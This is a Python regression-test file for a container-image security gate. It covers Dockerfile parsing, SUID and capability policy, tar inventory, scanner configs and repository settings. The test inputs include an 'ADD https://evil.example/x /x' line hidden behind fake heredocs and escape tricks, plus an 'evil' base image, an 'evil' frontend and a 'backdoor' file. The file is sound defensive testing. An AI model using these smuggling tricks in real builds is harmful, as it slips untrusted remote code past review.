"""Regression tests for the full-project review of 2026-12: one class per area.

The CI-gate findings (baseline of a push, plan.py pins, the documented exception) are covered
in base-gate/tests/test_base_gate.py.
"""
import io
import json
import os
import pathlib
import re
import subprocess
import sys
import tarfile
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[1]
for folder in ('scripts', 'ci', 'tests'):
    sys.path.insert(0, str(ROOT / folder))
import audit_repo_settings as audit  # noqa: E402
import check_additive_layers as additive  # noqa: E402
import evaluate as policy  # noqa: E402
import inventory_fs  # noqa: E402
import policy_fingerprint  # noqa: E402
import test_compare_sh  # noqa: E402
import test_policy  # noqa: E402
import test_v3_fixes  # noqa: E402
from check_dockerfile_bases import analyse, logical_instructions, read_dockerfile  # noqa: E402

try:
    import yaml
except ImportError:
    yaml = None

PREFIX = 'ghcr.io/example-org/approved/'
FROM = f'FROM {PREFIX}x@sha256:{"a" * 64}\n'
ADD = 'ADD https://evil.example/x /x\n'
CAPABILITY = 'SCHILY.xattr.security.capability'


def instructions(text):
    return [instruction for _, instruction in logical_instructions(text)]


class DockerfileParserTests(unittest.TestCase):
    """The checker must see every instruction Docker executes (expected values: BuildKit's parser)."""

    def assertHiddenAddRefused(self, text):
        with self.assertRaisesRegex(ValueError, 'ADD is prohibited'):
            analyse(text, PREFIX)

    def test_fake_heredocs_hide_nothing(self):
        for line in ('LABEL x=<<EOF', 'ENV x=<<EOF', 'RUN echo "<<EOF"', "RUN echo '<<EOF'", 'RUN echo \\<<EOF',
                     'RUN echo x<<EOF', 'RUN echo $((1<<3))', 'RUN ["sh", "-c", "cat <<EOF"]', 'RUN cat <<<EOF'):
            with self.subTest(line=line):
                self.assertHiddenAddRefused(FROM + line + '\n' + ADD + 'RUN true \\\nEOF\n')

    def test_real_heredocs_are_still_skipped(self):
        for start, end in (('RUN <<EOF', 'EOF'), ('RUN cat <<-"EOF" > /x', '\tEOF'), ("RUN python3 3<<'PY-1'", 'PY-1'),
                           ('RUN echo "a b" && cat <<EOF', 'EOF'), ('COPY <<EOF /x', 'EOF')):
            with self.subTest(start=start):
                text = FROM + start + '\n' + ADD + end + '\nUSER 1\n'
                self.assertEqual(instructions(text), [FROM.strip(), start, 'USER 1'])
        self.assertEqual(instructions('RUN cat <<A <<B\nx\nA\ny\nB\nUSER 1'), ['RUN cat <<A <<B', 'USER 1'])

    def test_uncertain_heredocs_are_refused(self):
        for line in ('RUN cat << EOF', 'RUN echo ${x@y} <<EOF', 'RUN echo "x <<EOF', 'RUN cat <<$x',
                     'RUN cat <<E"O"F', 'RUN ["a", <<EOF', 'RUN cat <<EOF'):
            with self.subTest(line=line), self.assertRaises(ValueError):
                instructions(FROM + line + '\n' + ADD)

    def test_escaped_escape_character_does_not_continue_the_line(self):
        self.assertHiddenAddRefused(FROM + 'RUN echo a\\\\\n' + ADD)
        self.assertHiddenAddRefused('# escape=`\n' + FROM + 'RUN echo a``\n' + ADD)
        self.assertEqual(instructions('RUN a \\ \t\n# c\n\n  b\\\nc'), ['RUN a   bc'])

    def test_continuations_join_without_a_space(self):
        self.assertEqual(instructions('FR\\\nOM evil'), ['FROM evil'])

    def test_escape_directive_counts_only_where_docker_reads_it(self):
        for head in ('# note=a\n', '\n', '# plain comment\n'):
            with self.subTest(head=head):
                self.assertHiddenAddRefused(head + '# escape=`\n' + FROM + 'RUN echo a `\n' + ADD)
        self.assertEqual(instructions('# check=skip=all\n# escape=`\nRUN a `\nb'), ['RUN a b'])
        for text in ('# escape=`\n# escape=\\\n', '# escape=x\n'):
            with self.subTest(text=text), self.assertRaises(ValueError):
                instructions(text + FROM)

    def test_line_ends_only_docker_or_only_python_knows_are_refused(self):
        for char in ('\r', '\x0b', '\x0c', '\x85', '\u2028'):
            with self.subTest(char=char), tempfile.TemporaryDirectory() as tmp:
                path = pathlib.Path(tmp, 'Dockerfile')
                path.write_bytes((FROM + f'# comment{char}RUN cat <<EOF\n' + ADD + '# x\nEOF\n').encode())
                with self.assertRaisesRegex(ValueError, 'control characters'):
                    analyse(read_dockerfile(path), PREFIX)
        self.assertEqual(instructions('RUN a \\\r\nb\r\nUSER 1\r\n'), ['RUN a b', 'USER 1'])

    def test_other_frontend_selectors_are_refused(self):
        for text in ('// syntax=evil/frontend\n' + FROM, '{"syntax": "evil/frontend"}\n'):
            with self.subTest(text=text), self.assertRaises(ValueError):
                instructions(text)


class PolicyTests(test_policy.PolicyTests):
    """evaluate.py, on the fixture of test_policy.py (whose own tests are not run again)."""

    def item(self, mode, uid=0, gid=0, sha='c', capability=None):
        return dict(test_policy.code(sha, mode, bool(int(mode, 8) & 0o6000)), uid=uid, gid=gid,
                    security_attrs={CAPABILITY: capability} if capability else {})

    def curl(self, old, new):
        """The package that owns usr/bin/curl has a version bump, so other changes are routine."""
        self.old_fs['files']['usr/bin/curl'], self.new_fs['files']['usr/bin/curl'] = old, new
        return self.run_policy()

    def test_sgid_to_suid_blocks(self):
        for old, new in ((self.item('0o2755', gid=42), self.item('0o4755')),
                         (self.item('0o4755'), self.item('0o6755')),
                         (self.item('0o4755', uid=7), self.item('0o4755')),
                         (self.item('0o2755', gid=42), self.item('0o2755'))):
            with self.subTest(old=old, new=new):
                self.assertIn("newly privileged (SUID/SGID) files: ['usr/bin/curl']",
                              ' '.join(self.curl(old, new)['block_reasons']))

    def test_unchanged_or_dropped_privilege_does_not_block(self):
        for old, new in ((self.item('0o4755'), self.item('0o4755', sha='d')),
                         (self.item('0o6755'), self.item('0o2755'))):
            with self.subTest(old=old, new=new):
                self.assertEqual(self.curl(old, new)['block_reasons'], [])

    def test_other_owner_change_on_a_privileged_file_needs_attention(self):
        result = self.curl(self.item('0o2755', gid=101), self.item('0o2755', gid=102))
        self.assertEqual(result['block_reasons'], [])
        self.assertIn('owner or group changed on SUID/SGID files', ' '.join(result['attention_reasons']))

    def test_gained_or_changed_capability_blocks(self):
        for old, new in ((None, 'h1'), ('h1', 'h2')):
            with self.subTest(old=old, new=new):
                result = self.curl(self.item('0o755', capability=old), self.item('0o755', capability=new))
                self.assertIn("new or changed Linux capabilities: ['usr/bin/curl']", ' '.join(result['block_reasons']))
        for old, new in (('h1', 'h1'), ('h1', None)):
            with self.subTest(old=old, new=new):
                result = self.curl(self.item('0o755', capability=old), self.item('0o755', capability=new))
                self.assertEqual(result['block_reasons'], [])

    def self_comparison(self):
        self.run_policy()                       # writes the report files
        return ' '.join(policy.evaluate(self.root, ['linux/amd64'], 'verified', 'verified', self.policy,
                                        self_comparison=True)['attention_reasons'])

    def test_self_comparison_lists_capabilities_and_links(self):
        self.new_fs['files']['usr/bin/ping'] = self.item('0o755', capability='h1')
        self.new_fs['symlinks'] = {'usr/lib/foo': '/tmp'}
        reasons = self.self_comparison()
        self.assertIn("1 files with Linux capabilities: ['usr/bin/ping']", reasons)
        self.assertIn("1 symlinks into watched locations: ['usr/lib/foo']", reasons)

    def test_links_to_a_watched_directory_itself(self):
        for target in ('/tmp', '/tmp/', '//tmp', '../../tmp', '../../../../tmp', '../../../../tmp/x', '/root', '/run', '/tmp/x'):
            with self.subTest(target=target):
                self.new_fs['symlinks'] = {'usr/lib/foo': target}
                self.assertIn("symlinks into watched locations: ['usr/lib/foo']",
                              ' '.join(self.run_policy()['attention_reasons']))
        for target in ('/tmpfiles', '/usr/lib/bar', 'tmp', '/'):
            with self.subTest(target=target):
                self.new_fs['symlinks'] = {'usr/lib/foo': target}
                self.assertNotIn('watched locations', ' '.join(self.run_policy()['attention_reasons']))

    def test_unsafe_root_directory(self):
        good = {'mode': '0o755', 'uid': 0, 'gid': 0, 'security_attrs': {}}
        for bad in (dict(good, mode='0o777'), dict(good, uid=1000)):
            for old in (None, good):
                with self.subTest(bad=bad, old=old):
                    self.old_fs['root_directory'], self.new_fs['root_directory'] = old, bad
                    self.assertIn('the root directory / is', ' '.join(self.run_policy()['block_reasons']))
            self.old_fs['root_directory'] = bad
            result = self.run_policy()
            self.assertEqual(result['block_reasons'], [])
            self.assertIn('as in the baseline', ' '.join(result['attention_reasons']))
        for old, new in ((good, good), (None, good), (good, None)):
            with self.subTest(old=old, new=new):
                self.old_fs['root_directory'], self.new_fs['root_directory'] = old, new
                self.assertNotIn('root directory', ' '.join(self.run_policy()['review_reasons']))

    def test_cut_lists_say_so_and_the_decision_has_everything(self):
        for i in range(100):
            self.new_fs['files'][f'etc/f{i:03}'] = test_policy.code()
        self.new_fs['files']['usr/local/bin/backdoor'] = test_policy.code()
        result = self.run_policy()
        [reason] = [r for r in result['attention_reasons'] if 'watched locations' in r]
        self.assertIn('and 86 more (101 in total', reason)
        details = result['platforms']['linux/amd64']
        self.assertEqual(len(details['watched_files']), 101)
        self.assertIn('usr/local/bin/backdoor', details['new_code_files'])


for _name in dir(test_policy.PolicyTests):     # inherit the fixture only
    if _name.startswith('test_') and _name not in vars(PolicyTests):
        setattr(PolicyTests, _name, None)


class InventoryTests(unittest.TestCase):
    def inventory(self, *members):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode='w', format=tarfile.PAX_FORMAT) as tf:
            for info in members:
                tf.addfile(info, io.BytesIO(b'x' * info.size))
        buf.seek(0)
        return inventory_fs.inventory(buf)

    def member(self, name, kind=tarfile.REGTYPE, **fields):
        info = tarfile.TarInfo(name)
        info.type = kind
        for key, value in fields.items():
            setattr(info, key, value)
        return info

    def test_root_directory_is_recorded(self):
        file = self.member('etc/x')
        for name in ('.', './', '/'):
            with self.subTest(name=name):
                result = self.inventory(self.member(name, tarfile.DIRTYPE, mode=0o777, uid=1000), file)
                self.assertEqual((result['root_directory']['mode'], result['root_directory']['uid']), ('0o777', 1000))
                self.assertNotIn('/', result['directories'])
        self.assertIsNone(self.inventory(file)['root_directory'])
        with self.assertRaisesRegex(ValueError, 'Duplicate'):
            self.inventory(self.member('.', tarfile.DIRTYPE), self.member('./', tarfile.DIRTYPE), file)

    def test_binary_capability_and_non_utf8_name(self):
        # cap_setuid+ep as the kernel stores it: byte 0x80 is not valid UTF-8.
        value = b'\x01\0\0\x02\x80\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0'.decode('utf-8', 'surrogateescape')
        records = b''
        for key, data in ((CAPABILITY.encode(), value.encode('utf-8', 'surrogateescape')), (b'path', b'usr/bin/n\xe9w')):
            body = b' ' + key + b'=' + data + b'\n'
            size = len(body) + len(str(len(body)))
            size = len(body) + len(str(size))
            records += str(size).encode() + body
        header = tarfile.TarInfo('pax')
        header.type, header.size = tarfile.XHDTYPE, len(records)
        entry = tarfile.TarInfo('usr/bin/new')
        entry.mode = 0o755
        raw = (header.tobuf(tarfile.USTAR_FORMAT) + records.ljust(-(-len(records) // 512) * 512, b'\0')
               + entry.tobuf(tarfile.USTAR_FORMAT) + b'\0' * 1024)
        with tempfile.TemporaryDirectory() as tmp:
            out = pathlib.Path(tmp, 'fs.json')
            result = subprocess.run([sys.executable, '-I', str(ROOT / 'scripts/inventory_fs.py'), str(out)],
                                    input=raw, capture_output=True)
            self.assertEqual(result.returncode, 0, result.stderr.decode())
            [(path, item)] = json.loads(out.read_text())['files'].items()
        self.assertEqual(os.fsencode(path), b'usr/bin/n\xe9w')
        self.assertIn(CAPABILITY, item['security_attrs'])

    def test_additive_layer_check_accepts_non_utf8_names(self):
        name = b'usr/n\xe9w'.decode('utf-8', 'surrogateescape')
        self.assertEqual(additive._norm('./' + name), name)


class ScannerConfigTests(unittest.TestCase):
    """No scan may pick up a .grype.yaml/.syft.yaml from the working or home directory."""

    def test_every_scanner_call_names_its_config(self):
        calls = []
        for path in [*ROOT.glob('scripts/*.sh'), *ROOT.glob('ci/*.sh'), *ROOT.glob('base-gate/*.sh'),
                     *ROOT.glob('.github/workflows/*.yml')]:
            calls += re.findall(r'(?m)^\s*(?:run: )?((?:grype|syft) .*)$', path.read_text())
        self.assertGreaterEqual(len(calls), 8)
        for call in calls:
            with self.subTest(call=call):
                self.assertRegex(call, rf'--config "?\S*policy/{call.split()[0]}\.yaml')

    def test_configs_are_fingerprinted_and_set_nothing(self):
        for name in ('policy/grype.yaml', 'policy/syft.yaml'):
            self.assertIn(name, policy_fingerprint.BASE_FILES)
            lines = (ROOT / name).read_text().splitlines()
            self.assertTrue(lines and all(line.startswith('#') for line in lines), name)

    def test_compare_sh_passes_existing_config_files(self):
        case = test_compare_sh.CompareShTests('test_differences_found_is_not_a_failure')
        case.setUp()
        try:
            for tool in ('grype', 'syft'):
                stub = case.tmp / 'bin' / tool
                stub.write_text(stub.read_text().replace(
                    'bash\n', 'bash\nwhile [[ $# -gt 0 && "$1" != --config ]]; do shift; done; [[ -f "$2" ]] || exit 9\n'
                    if tool == 'grype' else
                    'bash\nc=""; p=""; for a in "$@"; do [[ "$p" != --config ]] || c="$a"; p="$a"; done; [[ -f "$c" ]] || exit 9\n', 1))
            result = case.run_compare()
            self.assertEqual(result.returncode, 0, result.stderr)
        finally:
            case.tearDown()


class RequiredChecksTests(unittest.TestCase):
    def failures(self, contexts, key='checks'):
        s = test_v3_fixes.Finding13RepositorySettingsAuditTests().good()
        s['main_branch_protection']['required_status_checks'] = {
            key: [{'context': c} for c in contexts] if key == 'checks' else contexts}
        classic = audit.audit(s)
        s.pop('main_branch_protection')
        s['rulesets'].append({
            'name': 'main', 'target': 'branch', 'enforcement': 'active', 'bypass_actors': [],
            'conditions': {'ref_name': {'include': ['~DEFAULT_BRANCH'], 'exclude': []}},
            'rules': [{'type': 'deletion'},
                      {'type': 'pull_request', 'parameters': {'required_approving_review_count': 1,
                                                              'dismiss_stale_reviews_on_push': True}},
                      {'type': 'required_status_checks',
                       'parameters': {'required_status_checks': [{'context': c} for c in contexts]}}]})
        self.assertEqual(classic, audit.audit(s))      # both forms are judged alike
        return classic

    def test_all_three_checks_are_needed_by_name(self):
        names = list(audit.REQUIRED_CHECKS)
        self.assertEqual(self.failures(names), [])
        self.assertEqual(self.failures(names + ['more']), [])
        self.assertEqual(self.failures(names, key='contexts'), [])
        for missing in names:
            with self.subTest(missing=missing):
                [failure] = self.failures([n for n in names if n != missing])
                self.assertIn('base-image-gate', failure)

    @unittest.skipIf(yaml is None, 'PyYAML required')
    def test_names_match_the_workflows_and_the_setup_script(self):
        jobs = set()
        for name in ('security-pr.yml', 'example-app-ci.yml'):
            data = yaml.safe_load((ROOT / '.github/workflows' / name).read_text())
            jobs |= {job.get('name', key) for key, job in data['jobs'].items()}
        self.assertLessEqual(set(audit.REQUIRED_CHECKS), jobs)
        script = (ROOT / 'setup/configure_repo.sh').read_text()
        self.assertEqual(re.findall(r'"context":"([^"]+)"', script), list(audit.REQUIRED_CHECKS))


class ConfigureRepoTests(unittest.TestCase):
    """setup/configure_repo.sh against a stub gh; it must stop at the first secret it cannot save."""

    def run_setup(self, failing):
        with tempfile.TemporaryDirectory() as tmp:
            tmp = pathlib.Path(tmp)
            (tmp / 'bin').mkdir()
            (tmp / 'keys').mkdir()
            for name in ('approval', 'app', 'verifier', 'gate'):
                for ext in ('key', 'pub'):
                    (tmp / 'keys' / f'{name}.{ext}').write_text('x')
            for tool, body in (('cosign', 'exit 0'), ('gh', '''
case "$*" in
  *permissions.admin*) echo true ;;
  "secret set "*) cat > /dev/null; [[ "$3" != "$FAILING" ]] || { echo "HTTP 500" >&2; exit 1; } ;;
  "api user "*) echo 1 ;;
esac''')):
                (tmp / 'bin' / tool).write_text('#!/usr/bin/env bash\n' + body + '\n')
                (tmp / 'bin' / tool).chmod(0o755)
            return subprocess.run(['bash', str(ROOT / 'setup/configure_repo.sh')], input='a\nb\n', text=True,
                                  capture_output=True, env=dict(
                                      os.environ, PATH=f'{tmp}/bin:{os.environ["PATH"]}', FAILING=failing,
                                      KEY_DIR=str(tmp / 'keys'), REPO='o/r', SKIP_RULESETS='1'))

    def test_failed_public_key_upload_stops_the_setup(self):
        for name in ('APPROVAL_PUBKEY_B64', 'RELEASE_GATE_PUBKEY_B64'):
            with self.subTest(name=name):
                result = self.run_setup(name)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(f'could not save the secret {name}', result.stderr)
                self.assertNotIn('4. Environments', result.stdout)

    def test_working_uploads_continue(self):
        result = self.run_setup('none')
        self.assertIn('RELEASE_GATE_PUBKEY_B64', result.stdout)
        self.assertIn('4. Environments', result.stdout)


if __name__ == '__main__':
    unittest.main()
